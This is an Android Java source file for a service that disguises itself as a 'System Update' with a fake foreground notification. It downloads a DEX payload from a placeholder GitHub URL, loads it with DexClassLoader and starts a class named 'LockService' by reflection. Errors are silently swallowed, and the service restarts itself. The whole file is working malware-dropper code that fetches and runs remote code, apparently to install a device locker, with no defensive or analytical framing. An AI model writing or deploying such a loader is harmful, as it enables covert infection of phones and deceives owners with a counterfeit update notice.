package com.android.system.update;
import android.app.*;
import android.content.*;
import android.os.*;
import dalvik.system.DexClassLoader;
import java.io.*;
import java.net.*;

public class LoaderService extends Service {
    static final String PAYLOAD_URL = "https://raw.githubusercontent.com/USER/REPO/main/payload.dex";

    @Override public int onStartCommand(Intent i, int f, int id) {
        startForeground(1, notif());
        new Thread(new Runnable() {
            @Override public void run() {
                try {
                    File out = new File(getFilesDir(), "payload.dex");
                    if (!out.exists()) {
                        HttpURLConnection c = (HttpURLConnection) new URL(PAYLOAD_URL).openConnection();
                        c.setRequestMethod("GET");
                        InputStream in = c.getInputStream();
                        FileOutputStream fos = new FileOutputStream(out);
                        byte[] buf = new byte[8192];
                        int n;
                        while ((n = in.read(buf)) > 0) fos.write(buf, 0, n);
                        fos.close();
                        in.close();
                    }
                    DexClassLoader dcl = new DexClassLoader(
                        out.getAbsolutePath(),
                        getDir("dex", 0).getAbsolutePath(),
                        null,
                        getClassLoader()
                    );
                    Class<?> c = dcl.loadClass("com.android.system.payload.LockService");
                    java.lang.reflect.Method m = c.getMethod("start", Context.class);
                    m.invoke(null, LoaderService.this);
                } catch (Exception e) {}
            }
        }).start();
        return START_STICKY;
    }

    Notification notif() {
        Notification.Builder b;
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel("sys", "System Update", NotificationManager.IMPORTANCE_LOW);
            ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);
            b = new Notification.Builder(this, "sys");
        } else b = new Notification.Builder(this);
        b.setContentTitle("System Update").setContentText("Updating...")
         .setSmallIcon(android.R.drawable.ic_lock_lock);
        return b.build();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
